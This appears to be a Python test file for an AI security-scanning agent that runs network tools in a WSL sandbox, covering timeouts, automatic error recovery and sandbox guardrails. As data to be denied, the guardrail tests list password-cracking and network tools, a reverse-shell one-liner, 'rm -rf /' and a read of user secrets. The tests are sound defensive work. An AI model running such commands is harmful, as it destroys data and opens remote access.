"""Unit & integration tests for proactive error recovery, dynamic timeouts, and WSL sandbox."""

from __future__ import annotations

import sys
import unittest
from pathlib import Path
from unittest.mock import patch

BACKEND_DIR = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(BACKEND_DIR))

from app.agent import Agent, _heuristic_recover
from app.config import default_config
from app.models import Plan, ToolCall, XAIRecord
from app.tools.adapters import CurlTool, DigTool, GobusterTool, NiktoTool, NmapTool, NucleiTool, PingTool
from app.tools.base import _clean_terminal_text
from app.tools.toolbox import ToolBox
from app.tools.wsl_sandbox import WSLCustomTool, WSLExecTool, WSLInstallTool


class DynamicTimeoutTests(unittest.TestCase):
    def setUp(self):
        self.cfg = default_config()

    def test_per_tool_dynamic_timeouts_are_not_uniform_default(self):
        ping_t = PingTool(self.cfg).recommended_timeout("scanme.nmap.org")
        dig_t = DigTool(self.cfg).recommended_timeout("example.com")
        nmap_fast = NmapTool(self.cfg).recommended_timeout("scanme.nmap.org", ["-F", "--open"])
        nmap_deep = NmapTool(self.cfg).recommended_timeout("scanme.nmap.org", ["-sV", "--script=http-title"])
        nikto_short = NiktoTool(self.cfg).recommended_timeout("http://scanme.nmap.org", ["-maxtime", "20s"])
        nikto_def = NiktoTool(self.cfg).recommended_timeout("http://scanme.nmap.org", [])
        gobuster_ext = GobusterTool(self.cfg).recommended_timeout("http://scanme.nmap.org", ["dir", "-x", "html,txt"])

        self.assertLess(ping_t, nmap_fast)
        self.assertLess(dig_t, nmap_deep)
        self.assertLess(nmap_fast, nmap_deep)
        self.assertLess(nikto_short, nikto_def)
        self.assertGreater(gobuster_ext, 150)

    def test_nikto_cleans_benign_maxtime_stderr(self):
        nikto = NiktoTool(self.cfg)
        cleaned = nikto.clean_stderr("+ ERROR: Host maximum execution time of 75 seconds reached\nReal warning", "ok")
        self.assertEqual(cleaned, "Real warning")

    def test_nuclei_supports_cve_flags_and_generous_timeouts(self):
        nuclei = NucleiTool(self.cfg)
        cmd_as = nuclei.build_command("http://scanme.nmap.org", ["-as", "-severity", "critical,high,medium"])
        self.assertIn("-as", cmd_as)
        self.assertNotIn("http/technologies/", cmd_as)
        self.assertIn("10", cmd_as)

        cmd_cve = nuclei.build_command("http://scanme.nmap.org", ["-tags", "cve,apache", "-severity", "critical,high"])
        self.assertIn("cve,apache", cmd_cve)
        self.assertGreaterEqual(nuclei.recommended_timeout("http://scanme.nmap.org", ["-tags", "cve"]), 480)
        summary = nuclei.summarize("http://scanme.nmap.org", "[CVE-2021-41773] [http] [critical] http://scanme.nmap.org")
        self.assertIn("CVE-2021-41773", summary)

    def test_clean_terminal_text_strips_ansi_and_progress(self):
        raw = "\x1b[32mProgress: 10%\rProgress: 100%\x1b[0m\nLine two\r\n"
        self.assertEqual(_clean_terminal_text(raw), "Progress: 100%\nLine two")


class WSLSandboxGuardrailTests(unittest.TestCase):
    def setUp(self):
        self.cfg = default_config()

    def test_wsl_run_allows_safe_utilities_and_blocks_offensive_or_shells(self):
        wt = WSLCustomTool(self.cfg)
        cmd = wt.build_command("example.com", ["nslookup", "-type=MX"])
        self.assertEqual(cmd, ["nslookup", "-type=MX", "example.com"])

        for bad_bin in ("john", "hashcat", "medusa", "ncrack", "responder", "aircrack-ng", "socat"):
            res = wt.run("example.com", [bad_bin])
            self.assertEqual(res["status"], "denied", f"{bad_bin} must be denied")

        mnt_res = wt.run("example.com", ["nslookup", "/mnt/c/Windows/System32"])
        self.assertEqual(mnt_res["status"], "denied")

    def test_wsl_install_blocks_offensive_packages_and_domains(self):
        wi = WSLInstallTool(self.cfg)
        for pkg in ("john", "hashcat", "medusa", "ncrack", "responder", "aircrack-ng"):
            res = wi.run(pkg)
            self.assertEqual(res["status"], "denied")
        domain_res = wi.run("example.com")
        self.assertEqual(domain_res["status"], "failed")

    def test_toolbox_includes_wsl_sandbox_tools(self):
        tb = ToolBox(self.cfg)
        self.assertTrue(tb.has("wsl_run"))
        self.assertTrue(tb.has("wsl_exec"))
        self.assertTrue(tb.has("wsl_install"))
        self.assertTrue(tb.is_allowed("wsl_run"))
        self.assertTrue(tb.is_allowed("wsl_exec"))
        self.assertTrue(tb.is_allowed("wsl_install"))

    def test_wsl_exec_allows_pipelines_and_blocks_destructive_or_offensive(self):
        we = WSLExecTool(self.cfg)
        dry = we.run("nbpfunds.com", ["echo | openssl s_client -connect nbpfunds.com:443 | openssl x509 -noout -dates"], dryrun=True)
        self.assertEqual(dry["status"], "dryrun")
        for bad in ("rm -rf /", "john --wordlist=a.txt", "cat /mnt/c/Users/secret", "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1"):
            res = we.run("example.com", [bad])
            self.assertEqual(res["status"], "denied", f"{bad} must be denied")

    def test_curl_enforces_minimum_timeout_and_ipv4(self):
        ct = CurlTool(self.cfg)
        cmd = ct.build_command("https://nbpfunds.com", ["-I", "-L", "--max-time", "15"])
        self.assertIn("-4", cmd)
        idx = cmd.index("--max-time")
        self.assertGreaterEqual(int(cmd[idx + 1]), 45)


class ProactiveRecoveryEngineTests(unittest.TestCase):
    def setUp(self):
        self.cfg = default_config()
        self.tb = ToolBox(self.cfg)

    def test_heuristic_recoveries_cover_common_errors(self):
        missing = ToolCall(tool="wsl_run", target="example.com", args=["drill"], stderr="'drill' binary not installed in WSL (Ubuntu).")
        rec_install = _heuristic_recover(missing, [missing], installs_used=0)
        self.assertEqual(rec_install["action"], "install_and_run")
        self.assertEqual([s["tool"] for s in rec_install["steps"]], ["wsl_install", "wsl_run"])

        ssl_refused = ToolCall(tool="sslscan", target="scanme.nmap.org", stderr="Could not open a connection to host (Connection refused)")
        rec_ssl = _heuristic_recover(ssl_refused, [ssl_refused], installs_used=0)
        self.assertEqual(rec_ssl["action"], "pivot_tool")
        self.assertEqual(rec_ssl["steps"][0]["tool"], "curl")

        https_err = ToolCall(tool="curl", target="https://scanme.nmap.org", stderr="curl: (7) Failed to connect: Connection refused")
        rec_http = _heuristic_recover(https_err, [https_err], installs_used=0)
        self.assertEqual(rec_http["action"], "retry_adjusted")
        self.assertEqual(rec_http["steps"][0]["target"], "http://scanme.nmap.org")

        curl_to = ToolCall(tool="curl", target="https://nbpfunds.com", stderr="curl: (28) Operation timed out after 15001 milliseconds")
        rec_curl = _heuristic_recover(curl_to, [curl_to], installs_used=0)
        self.assertEqual(rec_curl["action"], "retry_adjusted")
        self.assertEqual(rec_curl["steps"][0]["tool"], "curl")
        self.assertIn("--http1.1", rec_curl["steps"][0]["args"])

    def test_agent_executes_recovery_queue_and_populates_xai_recoveries(self):
        agent = Agent(self.cfg, self.tb)
        events = []

        def fake_decide(user_text, executed, installs_used, dryrun=False):
            if len(executed) == 0:
                return {
                    "action": "run_tool",
                    "intent": "Audit SSL on scanme.nmap.org",
                    "thought": "Start with sslscan on port 443.",
                    "step": {"tool": "sslscan", "target": "scanme.nmap.org", "args": [], "timeout_s": 120, "reason": "Check TLS."},
                }
            if len(executed) == 1 and executed[0].status == "failed":
                return {
                    "action": "run_tool",
                    "intent": "Audit SSL on scanme.nmap.org",
                    "thought": "sslscan refused on 443; pivoting to curl HTTP inspection.",
                    "recovery": {"failed_tool": "sslscan", "strategy": "pivot_tool", "reason": "Inspect HTTP headers on port 80 instead."},
                    "step": {"tool": "curl", "target": "http://scanme.nmap.org", "args": ["-I", "-L"], "timeout_s": 60, "reason": "Inspect HTTP headers."},
                }
            return {
                "action": "finish",
                "intent": "Audit SSL on scanme.nmap.org",
                "thought": "Finished after verifying Apache 2.4.7 over HTTP.",
                "final_synthesis": "Recovered automatically after port 443 refusal via curl HTTP check.",
            }

        def fake_run(name, target, args=None, dryrun=False, timeout=None):
            if name == "sslscan":
                return {
                    "tool": "sslscan",
                    "target": target,
                    "args": args or [],
                    "status": "failed",
                    "exit_code": 1,
                    "stdout": "",
                    "stderr": "ERROR: Could not open a connection to host scanme.nmap.org on port 443 (Connection refused).",
                    "duration_s": 0.4,
                    "timeout_s": 180,
                    "summary": "",
                    "command": f"sslscan --no-colour {target}",
                }
            return {
                "tool": name,
                "target": target,
                "args": args or [],
                "status": "ok",
                "exit_code": 0,
                "stdout": "HTTP/1.1 200 OK\nServer: Apache/2.4.7",
                "stderr": "",
                "duration_s": 0.5,
                "timeout_s": 60,
                "summary": f"{name} succeeded on {target}",
                "command": f"curl -I -L {target}",
            }

        with (
            patch.object(agent.planner, "decide_next_step", side_effect=fake_decide),
            patch.object(self.tb, "run", side_effect=fake_run),
        ):
            executed_plan = agent.plan_and_execute("Audit SSL on scanme.nmap.org", on_event=events.append)

        self.assertEqual([s.tool for s in executed_plan.steps], ["sslscan", "curl"])
        self.assertEqual(executed_plan.steps[0].status, "failed")
        self.assertEqual(executed_plan.steps[1].status, "ok")
        self.assertEqual(executed_plan.steps[1].recovery_of, "sslscan")
        self.assertEqual(len(executed_plan.xai.recoveries), 1)
        self.assertEqual(len(executed_plan.xai.decisions), 2)
        self.assertIn("Recovered automatically", executed_plan.xai.findings_summary)
        self.assertIn("ai_decision", [e["type"] for e in events])
        self.assertIn("step_completed", [e["type"] for e in events])

    def test_tool_name_tag_normalization_on_plan_and_recovery(self):
        from app.agent import Agent, _normalize_tool_name

        self.assertEqual(_normalize_tool_name("nmap[wsl]"), "nmap")
        self.assertEqual(_normalize_tool_name("curl (source=wsl)"), "curl")
        self.assertEqual(_normalize_tool_name("cve_nvd_search [mcp]"), "cve_nvd_search")

        agent = Agent(self.cfg, self.tb)
        observed_counts = []

        def fake_decide(user_text, executed, installs_used, dryrun=False):
            observed_counts.append(len(executed))
            if len(executed) == 0:
                return {
                    "action": "run_tool",
                    "intent": "Check SSL port 443",
                    "thought": "Run sslscan first.",
                    "step": {"tool": "sslscan[wsl]", "target": "scanme.nmap.org", "args": [], "timeout_s": 120},
                }
            if len(executed) == 1:
                # Verify real stderr/output was passed back to decide_next_step
                self.assertIn("Connection refused", executed[0].stderr)
                return {
                    "action": "run_tool",
                    "intent": "Check SSL port 443",
                    "thought": "Port 443 refused; check open ports with nmap.",
                    "recovery": {"failed_tool": "sslscan", "strategy": "pivot_tool", "reason": "Check open ports."},
                    "step": {"tool": "nmap[wsl]", "target": "scanme.nmap.org", "args": ["-p", "80,443", "--open"], "timeout_s": 180},
                }
            return {"action": "finish", "intent": "Check SSL port 443", "thought": "Done.", "final_synthesis": "Done."}

        def fake_run(name, target, args=None, dryrun=False, timeout=None):
            if name == "sslscan":
                return {
                    "tool": "sslscan",
                    "target": target,
                    "args": args or [],
                    "status": "failed",
                    "exit_code": 1,
                    "stdout": "",
                    "stderr": "Connection refused on port 443",
                    "duration_s": 0.2,
                    "timeout_s": 180,
                    "summary": "",
                    "command": f"sslscan --no-colour {target}",
                }
            return {
                "tool": name,
                "target": target,
                "args": args or [],
                "status": "ok",
                "exit_code": 0,
                "stdout": "80/tcp open http Apache httpd 2.4.7",
                "stderr": "",
                "duration_s": 0.4,
                "timeout_s": 180,
                "summary": f"{name} succeeded on {target}",
                "command": f"{name} {target}",
            }

        with (
            patch.object(agent.planner, "decide_next_step", side_effect=fake_decide),
            patch.object(self.tb, "run", side_effect=fake_run),
        ):
            executed_plan = agent.plan_and_execute("Check SSL port 443")

        self.assertEqual(observed_counts, [0, 1, 2])
        self.assertEqual([s.tool for s in executed_plan.steps], ["sslscan", "nmap"])
        self.assertEqual(executed_plan.steps[1].status, "ok")


if __name__ == "__main__":
    unittest.main()
